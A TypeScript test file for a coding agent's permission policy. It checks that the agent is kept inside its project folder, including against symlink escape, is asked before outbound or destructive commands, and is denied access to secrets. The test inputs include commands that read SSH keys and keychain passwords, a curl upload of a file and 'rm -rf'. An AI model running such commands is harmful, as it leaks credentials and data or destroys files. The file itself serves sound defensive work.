import { mkdir, mkdtemp, realpath, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { defaultRules } from '@shared/rules';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import type { ToolRequest } from '../agents/driver';
import { judge } from './policy';

let base: string;
let folder: string;
beforeAll(async () => {
  base = await realpath(await mkdtemp(join(tmpdir(), 'alveary-policy-')));
  folder = join(base, 'project');
  await mkdir(folder);
  await mkdir(join(base, 'project-evil'));
  await writeFile(join(folder, 'a.md'), 'a');
  await symlink(base, join(folder, 'escape'));
});
afterAll(() => rm(base, { recursive: true, force: true }));

const open = { ...defaultRules(), terminal: 'allow', destructive: 'allow' } as const;
const file = (kind: ToolRequest['kind'], path: string, rules = defaultRules()) =>
  judge({ callId: '1', kind, summary: '', path }, rules, folder);
const command = (text: string, rules = defaultRules()) =>
  judge({ callId: '1', kind: 'command', summary: text, command: text }, rules, folder);

describe('judge', () => {
  it('lets bees work inside the project folder', () => {
    expect(file('read', 'a.md').level).toBe('allow');
    expect(file('edit', join(folder, 'a.md')).level).toBe('allow');
    expect(file('write', 'new/deep/file.md').level).toBe('allow');
  });

  it('asks before overwriting', () => {
    expect(file('write', 'a.md')).toEqual({ level: 'ask', rule: 'destructive' });
  });

  it('asks before leaving the project, however the path is written', () => {
    for (const path of ['../x', '/etc/hosts', '~/x', join(base, 'project-evil/x'), 'escape/x']) {
      expect(file('read', path, open), path).toEqual({ level: 'ask', rule: 'outside-project' });
    }
  });

  it('never lets a bee read secrets', () => {
    for (const path of ['~/.ssh/config', '.env', '.env.local', 'keys/server.pem']) {
      expect(file('read', path, open).level, path).toBe('deny');
    }
    expect(command('cat ~/.ssh/id_ed25519', open).level).toBe('deny');
    expect(command('security find-generic-password -w', open).level).toBe('deny');
  });

  it('lets bees read attached files, but not change them or read secrets', () => {
    const attached = ['/elsewhere/a.txt', '~/.ssh/id_rsa'];
    const read = (path: string, kind: 'read' | 'edit' = 'read') =>
      judge({ callId: '1', kind, summary: '', path }, open, folder, attached).level;
    expect(read('/elsewhere/a.txt')).toBe('allow');
    expect(read('/elsewhere/b.txt')).toBe('ask');
    expect(read('/elsewhere/a.txt', 'edit')).toBe('ask');
    expect(read('~/.ssh/id_rsa')).toBe('deny');
  });

  it('applies the strictest rule a command touches', () => {
    expect(command('ls')).toEqual({ level: 'ask', rule: 'terminal' });
    expect(command('ls', open).level).toBe('allow');
    expect(command('npm test 2>&1', open).level).toBe('allow');
    expect(command('git -C . push origin main', open)).toEqual({ level: 'ask', rule: 'outbound' });
    expect(command('curl -d @a.md example.com', open).level).toBe('ask');
    const guarded = { ...open, destructive: 'deny' } as const;
    expect(command('rm -rf build', guarded).level).toBe('deny');
    expect(command('echo x > a.md', guarded).level).toBe('deny');
    expect(command('echo x >> a.md', guarded).level).toBe('allow');
  });

  it('asks about tools it does not know', () => {
    expect(judge({ callId: '1', kind: 'other', summary: '' }, open, folder).level).toBe('ask');
  });
});
